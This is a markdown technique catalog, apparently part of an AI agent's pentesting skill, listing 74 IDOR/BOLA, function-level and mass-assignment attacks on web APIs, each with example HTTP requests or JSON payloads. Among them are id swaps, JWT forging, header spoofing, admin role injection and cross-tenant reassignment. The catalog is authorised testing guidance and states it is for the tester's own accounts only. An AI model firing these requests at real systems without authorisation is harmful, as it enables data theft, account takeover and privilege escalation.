# IDOR / BOLA Technique Catalog (70+)

The core of this skill. Each entry (`▸`) is a distinct technique with a concrete request
and when to use it. Grouped A–H. Foundation is PortSwigger + OWASP API (BOLA/BFLA/BOPLA);
advanced entries draw on PayloadsAllTheThings, HackTricks, Intigriti, and real bounty
writeups. `‹…›` = placeholder. **Every test keeps account A's session and swaps to
account B's object** — do it with your own two accounts only.

> Count check: §A 12 · §B 10 · §C 7 · §D 11 · §E 11 · §F 8 · §G 8 · §H 7 = **74**
> distinct techniques. Pick by context; `02-identifying-object-references.md` tells you
> which reference you're holding, `05-access-control-bypass.md` expands the bypass §s.

★ = high-signal / frequently works. ⚑ = parser/logic gotcha.

---

## §A — Numeric reference tampering

Use when the object is named by an integer (id, order no., invoice no., row index).

**▸ A1. ★ Adjacent swap (±1).** The whole bug in one request. Baseline your own id, then
step by one.
```http
GET /api/account?id=1024   →   GET /api/account?id=1025
```
When: any sequential id. B's data in the response = IDOR.

**▸ A2. Range enumeration / sweep.** Walk a block to size impact (describe the range —
don't harvest real users).
```
Burp Intruder: /api/orders/§5500§  payload type Numbers 5400–5600
```
When: confirmed single swap; prove scale on your own accounts' range.

**▸ A3. Zero / negative / null id.** Edge ids often map to seed data, admin, or bypass a
filter.
```http
GET /api/user?id=0     GET /api/user?id=-1     GET /api/user?id=null
```
When: `id=<yours>` is guarded; `0`/`-1` may be ungarded fixtures.

**▸ A4. Integer overflow / very large id.** Wrap-around or type coercion past guard.
```http
GET /api/user?id=2147483648     ?id=99999999999999999999
```
When: strict-equality owner checks that assume in-range ints.

**▸ A5. Zero-padded id.** Loose parse treats it as the int but the equality check sees a
different string.
```http
GET /api/invoice?id=00001025
```
⚑ `"00001025" !== "1025"` in a string compare, but the DB casts both to `1025`.

**▸ A6. Float / decimal form.** `1025.0`, `1025.00` — DB casts to the row, authz string
compare misses.
```json
{"orderId": 1025.0}
```

**▸ A7. Hex / alt-radix equivalent.** `0x401` == `1025`; some parsers accept it, filters
don't.
```http
GET /api/order?id=0x401
```
([PayloadsAllTheThings](https://swisskyrepo.github.io/PayloadsAllTheThings/Insecure%20Direct%20Object%20References/))

**▸ A8. Scientific notation / signed.** `1.025e3`, `+1025` — coercion quirks.
```json
{"id": 1.025e3}
```

**▸ A9. Delimited multi-id string.** Backend splits and returns all.
```json
{"id": "1024,1025"}     {"ids": "1024;1025"}
```
When: endpoint may loop/`IN()` the value. ([Intigriti](https://www.intigriti.com/blog/news/idor-a-complete-guide-to-exploiting-advanced-idor-vulnerabilities))

**▸ A10. Wildcard substitution.** Some backends expand `*`/`%`/`_`/`.` to "all".
```http
GET /api/users/*      GET /api/users/%      GET /api/users/_
```
([PayloadsAllTheThings](https://swisskyrepo.github.io/PayloadsAllTheThings/Insecure%20Direct%20Object%20References/))
When: path/id reaches a query builder or glob.

**▸ A11. ★ Static keyword → explicit id.** Replace `me`/`self`/`current` with a numeric
id; the "self" path often skips the ownership check that the id path needs.
```http
GET /api/users/me      →      GET /api/users/1025
```
([Intigriti](https://www.intigriti.com/blog/news/idor-a-complete-guide-to-exploiting-advanced-idor-vulnerabilities))

**▸ A12. Epoch/timestamp id.** When the id *is* a time value, fuzz around a known
creation moment.
```http
GET /api/export?ts=1695574808
```

---

## §B — Encoded / hashed / obfuscated references

Use when the id isn't a bare int. **Decode → edit → re-encode → send.** Encoding is not
authorization ([OWASP IDOR Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Insecure_Direct_Object_Reference_Prevention_Cheat_Sheet.html)).

**▸ B1. ★ Base64 decode-edit-encode.** Decode, change the inner id, re-encode (mind
base64url + padding).
```
dXNlcjoxMDI0  →  base64 -d  →  user:1024  →  user:1025  →  base64  →  dXNlcjoxMDI1
```

**▸ B2. Hex / URL-decode the id.** `%37%35%33%31` → `7531`; edit the digits, re-encode.

**▸ B3. Double / mixed encoding.** When a gateway decodes once and the app again.
```
%2531%2530%2532%2535   (→ %31%30%32%35 → 1025)
```

**▸ B4. ★ Compute a hash from a guessable pre-image.** Token is `md5/sha1/sha256` of an
enumerable value → generate it yourself.
```
md5("victim@mail.com") = 9f9d51bc70ef21ca5c14f307980a29d8
```
When: 32/40/64-hex token and you know/guess the victim's email/username/id.

**▸ B5. Hashids / Sqids decode + increment.** Reversible obfuscation; decode with the
library (default/leaked salt), bump the int, re-encode.
```
sqids.decode("86Rf07") = [1024]  →  encode([1025]) = "…"
```

**▸ B6. MongoDB ObjectId fuzz.** Hold machine/PID bytes, vary timestamp+counter.
```
5ae9b90a 2c144b 9def 01ec37  →  increment trailing counter / set timestamp near target
```
([PayloadsAllTheThings](https://swisskyrepo.github.io/PayloadsAllTheThings/Insecure%20Direct%20Object%20References/))

**▸ B7. Composite-key component swap.** Split and vary each part — especially the
tenant/org half.
```
org42:user1024  →  org42:user1025   (horizontal)   →  org43:user1  (cross-tenant)
```

**▸ B8. JWT claim swap / forge.** Change `sub`/`uid`/`account_id`/`tenant`/`role`; works
if unverified, `alg:none`, or weak/leaked key (see `jwt` skill).
```
{"sub":"1024","role":"user"}  →  {"sub":"1025","role":"admin"}  → re-sign
```
⚑ If the JWT is strongly signed but the *object id* comes from the body/path, ignore the
JWT and swap the body id — the token only authenticates you.

**▸ B9. ★ Signed-URL key swap.** Keep `signature`/`expires`, change the object key/file.
```http
GET /dl?file=report_1024.pdf&expires=…&signature=abc  →  file=report_1025.pdf (same sig)
```
When: signature covers a prefix/bucket, not the exact object.

**▸ B10. Slug ⇄ id pivot.** Map human slug to numeric id via one endpoint, swap on
another.
```http
GET /u/john.doe  (reveals id 1024)  →  GET /api/users/1025/private
```

---

## §C — UUID / GUID prediction & reuse

Use when the reference is a UUID. v1 is *predictable*; v4 you mostly *leak* (`04`).

**▸ C1. ★ UUIDv1 timestamp+node prediction.** v1 embeds a 60-bit timestamp + clock-seq +
node (often MAC). Reconstruct candidates around a known event.
```
95f6e264-bb00-11ec-8833-00155d01ef00  → time_low/mid/hi + node 00155d01ef00
```
([HackTricks UUID](https://book.hacktricks.wiki/en/pentesting-web/uuid-insecurities.html))

**▸ C2. ★ Sandwich attack.** Trigger two v1 UUIDs you *can* see (e.g. your own reset
links) immediately before/after the victim's; brute the small range between them.
```
request reset(you) → request reset(victim) → request reset(you)
 → victim's token UUID lies between your two timestamps → fuzz the gap
```
([Intruder](https://www.intruder.io/research/in-guid-we-trust))

**▸ C3. Node/MAC inference.** If the node byte-group is constant across your own UUIDs,
fix it and only vary time/clock-seq — collapses the search space.

**▸ C4. Weak-RNG v4 prediction.** `Math.random`, seeded PRNG, or `node-uuid<1.4.4`
(CVE-2015-8851) → v4s are brute/predictable. Collect many, test for structure.

**▸ C5. Cross-type UUID reuse.** A UUID exposed for one object type (a comment, a file)
is accepted by another endpoint for a *different*, sensitive type with no re-check.
```http
GET /api/documents/‹uuid-from-a-public-comment›
```

**▸ C6. Leaked-GUID swap.** Any v4 is moot if it's disclosed elsewhere (profile, email,
share link, Wayback — `04`); just use it.

**▸ C7. Low-entropy / incrementing GUID segments.** Some libs only randomize part of the
value; diff several real UUIDs to find the moving field and fuzz only it.

---

## §D — Reference *placement* & shape (move/duplicate/wrap the id)

Use when a direct swap is checked. Change *where/how* the id travels; keep the session.
Full matrix in `05`.

**▸ D1. ★ HTTP parameter pollution (duplicate param).** Server may read first, last, or
concat; the guard reads the other.
```http
GET /api/account?id=1024&id=1025        (guard sees 1024, data layer sees 1025)
POST … id=1024&id=1025
```
([Intigriti](https://www.intigriti.com/blog/news/idor-a-complete-guide-to-exploiting-advanced-idor-vulnerabilities))

**▸ D2. ★ Array wrapping.** `19` → `[19]`; the check unwraps differently than the query.
```json
{"id": 1025}  →  {"id": [1025]}  →  {"id": [1024,1025]}
```
([PayloadsAllTheThings](https://swisskyrepo.github.io/PayloadsAllTheThings/Insecure%20Direct%20Object%20References/))

**▸ D3. JSON object / nested wrapping.** Wrap the scalar so a shallow validator misses it.
```json
{"id": {"id": 1025}}     {"id": {"$ne": 1024}}   (NoSQL-adjacent)
```

**▸ D4. Type juggling.** Swap int↔string↔bool to dodge a type-strict guard but satisfy
the DB.
```json
{"id": "1025"}   {"id": true}   {"userId": ["1025"]}
```
([Intigriti](https://www.intigriti.com/blog/news/idor-a-complete-guide-to-exploiting-advanced-idor-vulnerabilities))

**▸ D5. ★ Relocate id: query → body → path → header.** The check may only inspect one
location.
```http
GET /api/doc/1024            →  GET /api/doc  {"id":1025}
POST /api/doc {"id":1024}     →  POST /api/doc/1025
… add header:  X-User-Id: 1025     X-Account-Id: 1025
```

**▸ D6. Add an unexpected id param.** Endpoint infers "you" from session; supply an
explicit id it *also* honors.
```http
GET /api/profile              →  GET /api/profile?user_id=1025
POST /api/cart/checkout       →  …&account_id=1025
```

**▸ D7. Duplicate id across locations (desync the checker).** Put your id where the guard
looks, the victim's where the data layer looks.
```http
POST /api/order/1024    body: {"orderId": 1025}
```
⚑ Classic "checked the path, trusted the body."

**▸ D8. Negative/boolean/wildcard in body (JSON variants).** Combine with A-series edge
values in JSON context.
```json
{"id": -1}   {"id": "*"}   {"id": "00001025"}   {"id": "1025.0"}
```

**▸ D9. Bulk / batch array.** Endpoints that accept many ids loop without per-item authz.
```json
POST /api/messages/read   {"ids": [1024,1025,1026,1027]}
```
When: "mark all / bulk delete / batch fetch" features.

**▸ D10. ★ GraphQL node(id:) + aliases/batching.** One weak resolver, hit N times per
request.
```graphql
query { a: node(id:"VXNlcjoxMDI1"){...on User{email}} 
        b: node(id:"VXNlcjoxMDI2"){...on User{email}} }
```
Decode→edit→re-encode the global id (B1); aliases amplify a single missed check
([Checkmarx batching](https://checkmarx.com/blog/didnt-notice-your-rate-limiting-graphql-batching-attack/)).

**▸ D11. Content-type / encoding switch.** Resend the same id as form/XML/multipart; a
different parser path may skip the check.
```http
Content-Type: application/json   →   application/xml  (<id>1025</id>)
```
([Intigriti](https://www.intigriti.com/blog/news/idor-a-complete-guide-to-exploiting-advanced-idor-vulnerabilities))

---

## §E — Verb & protocol-level access bypass

Use when the *endpoint* is guarded for one method/shape but not another. Detail: `05`.

**▸ E1. ★ HTTP method swap.** The read is checked; the write isn't (or vice-versa).
```http
GET /api/user/1025    (403)   →   POST/PUT/PATCH/DELETE /api/user/1025   (200)
```

**▸ E2. Unusual methods (HEAD/OPTIONS).** `HEAD` may run the `GET` handler minus the
auth filter; `OPTIONS`/CONNECT/TRACE sometimes slip guards.
```http
HEAD /api/admin/users/1025
```

**▸ E3. Method-override header.** Framework honors the override, guard keyed on the real
verb.
```http
POST /api/user/1025
X-HTTP-Method-Override: DELETE      (also _method=DELETE body/query)
```

**▸ E4. ★ Content-type switch to dodge a filter.** JSON body rejected → send
`x-www-form-urlencoded` or XML; a different binder skips the check.

**▸ E5. ★ API version downgrade.** Old versions linger without the newer authz fix.
```http
POST /api/v2/orders/1025   (403)   →   POST /api/v1/orders/1025   (200)
```
([Intigriti](https://www.intigriti.com/blog/news/idor-a-complete-guide-to-exploiting-advanced-idor-vulnerabilities))

**▸ E6. Trailing chars / extensions.** Route matcher and authz filter disagree.
```http
/api/user/1025      →   /api/user/1025.json   /api/user/1025/   /api/user/1025%00  /api/user/1025;foo
```

**▸ E7. Case / path-normalization variance.** `/ADMIN/…`, `//api//user/1025`,
`/api/./user/1025` ([PortSwigger](https://portswigger.net/web-security/access-control)).

**▸ E8. ★ `X-Original-URL` / `X-Rewrite-URL`.** Front-end authz keys on the request line;
app routes on the header.
```http
GET /anything
X-Original-URL: /api/admin/users/1025
```

**▸ E9. Referer-based gate bypass.** If access is granted when `Referer` contains an
allowed path, forge it.
```http
GET /api/admin/users/1025
Referer: https://app/admin
```

**▸ E10. URL-match discrepancy to a sibling.** Spring `…/1025.anything`, double slashes,
or a secondary/legacy route for the same object with no check.

**▸ E11. ★ Role / tenant header spoofing.** App trusts a header for identity/scope.
```http
X-User-Id: 1025     X-Tenant-Id: orgB     X-Role: admin     X-Forwarded-User: admin
```
When: micro-service behind a gateway that injects identity headers you can also set.

---

## §F — Function-level (BFLA) & privilege escalation

Use to reach a *function* you shouldn't call (vertical). ([OWASP API5](https://owasp.org/API-Security/editions/2023/en/0xa5-broken-function-level-authorization/))

**▸ F1. ★ Forced-browse an admin endpoint.** Call the privileged path directly as a
normal user.
```http
GET /api/admin/v1/users/all      GET /admin/dashboard
```

**▸ F2. Guess the admin verb/path from the user one.** Infer siblings from a known
endpoint's naming.
```http
GET /api/users/1025            →   GET /api/users/export_all
POST /api/users/1025/suspend   →   POST /api/users/1025/promote
```

**▸ F3. ★ Method flip to a privileged action.** The read is public, the write is admin —
but unguarded.
```http
GET /api/invites/‹guid›  (anyone)   →   POST /api/invites/new {"email":"‹you›","role":"admin"}
```
([OWASP API5 scenario](https://owasp.org/API-Security/editions/2023/en/0xa5-broken-function-level-authorization/))

**▸ F4. Create a privileged object.** Mint an admin invite/key/role directly.
```json
POST /api/invites/new   {"email":"‹you›@test","role":"admin"}
```

**▸ F5. ★ Horizontal → vertical pivot.** Swap onto an **admin's** object, then use that
account's exposed reset/password.
```http
GET /myaccount?id=456   (456 = admin; page leaks reset link / lets you set password)
```
([PortSwigger](https://portswigger.net/web-security/access-control))

**▸ F6. Multi-step process skip.** Steps 1–2 are guarded, the final submit isn't — post
it directly.
```http
POST /api/checkout/confirm   {"orderId":1025}   (skipping the owner-validated steps)
```

**▸ F7. Parameter-based role.** Role read from a client-controlled field.
```http
GET /home?admin=true       ?role=1       Cookie: role=admin
```
([PortSwigger](https://portswigger.net/web-security/access-control))

**▸ F8. Unlinked/obscure-but-leaked function.** A hidden admin path exposed only in JS;
grep the bundle and call it.
```
/administrator-panel-yb556   (found in main.js, no server-side gate)
```

---

## §G — Mass-assignment-adjacent write primitives (BOPLA)

Use on create/update endpoints — add fields the UI never sends. ([OWASP WSTG Mass Assignment](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/20-Testing_for_Mass_Assignment))

**▸ G1. ★ Inject `role`/`isAdmin`.** Flip yourself to privileged on signup/profile update.
```json
PUT /api/users/me   {"name":"x","role":"admin","isAdmin":true}
```
([OWASP WSTG](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/20-Testing_for_Mass_Assignment))

**▸ G2. ★ Reassign owner.** Change the object's owner to you (or an object to the victim).
```json
PATCH /api/documents/1025   {"ownerId": ‹you›}
```

**▸ G3. ★ Cross-tenant reassignment.** Move an object between tenants, or claim another
tenant's object.
```json
PATCH /api/projects/1025   {"tenantId":"orgB"}
```
(InvoiceShelf-style cross-tenant takeover pattern.)

**▸ G4. Set status/verified/approved/balance.** Privileged workflow fields.
```json
POST /api/orders   {"items":[…],"status":"paid","discount":100,"balance":0}
```

**▸ G5. ★ Overwrite the id on update (write IDOR).** Point an *update* at the victim's
record id.
```json
PUT /api/profile   {"id": 1025, "email":"‹you›@test"}     (1025 = victim)
```
⚑ The classic "update where id = body.id" with no owner clause.

**▸ G6. Nested-object privilege injection.** Hide the privileged field one level down.
```json
POST /api/users   {"user":{"name":"x","roles":[{"name":"admin"}]}}
```

**▸ G7. ★ Reflect a GET back into a POST/PUT.** Fetch your object, resend it with extra
fields appended — reveals which hidden fields the binder accepts.
```
GET /api/users/me → copy JSON → add "role":"admin","verified":true → PUT /api/users/me
```

**▸ G8. Create object attributed to the victim.** Spoof authorship/records.
```json
POST /api/posts   {"authorId": 1025, "body":"…"}     (1025 = victim)
```

---

## §H — Blind, second-order & multi-request

Use when you can't see the result in the immediate response. Confirm out-of-band (`01`).

**▸ H1. ★ Blind write confirmed via second account.** Do the write as A against B's
object, then log in as B (or read endpoint) to confirm.
```
PUT /api/user/1025 {"email":"‹you›"}  →  login as B → email changed = IDOR
```

**▸ H2. Blind delete confirmed via victim session.** `DELETE` returns `204`; B's object
is gone from B's view.
```http
DELETE /api/documents/1025      →  (B) 404 on their own doc = confirmed
```

**▸ H3. ★ Second-order via export/report job.** Store the target id in step 1; the job
reads it back unchecked in step 2.
```
POST /api/exports {"userId":1025,"schedule":"now"}  →  GET /api/exports/‹jobid›/download
```
([Intigriti](https://www.intigriti.com/blog/news/idor-a-complete-guide-to-exploiting-advanced-idor-vulnerabilities))

**▸ H4. Second-order via async/webhook/notification.** The side channel (email, webhook,
in-app notice) leaks B's object even when the sync response doesn't.

**▸ H5. Stored-id reuse across workflow.** An id captured in an early, guarded step is
trusted in a later, unguarded step (saved search, pinned report, "recent").

**▸ H6. ★ Cross-tenant isolation break.** Same id, second org — the tenant check is
missing/ignored.
```http
(logged into orgB)  GET /api/reports/1025   (1025 belongs to orgA) → orgA's report
```
([Steedos report](https://hackmd.io/@hieuPenguinnn/steedos-platform-reports-cross-tenant-idor))

**▸ H7. Referral / share-link IDOR.** A "share"/"invite"/"referral" id is predictable or
swappable, exposing or joining another user's resource.
```http
GET /share/‹token›    →   /share/‹token±1 or decoded+edited›
```

---

## Choosing fast

- Naïve numeric id? → §A, start A1/A11.
- Not a bare int? → identify it (`02`), then §B/§C (decode/predict).
- Direct swap blocked? → §D (placement/shape) then §E (verb/protocol).
- Want admin/privileged function? → §F (BFLA).
- Create/update endpoint? → §G (mass assignment / write IDOR).
- Can't see the result, or it's used later? → §H (blind/second-order), confirm from B.
- Multi-tenant SaaS? → always run §H6 with two **separate-org** accounts.
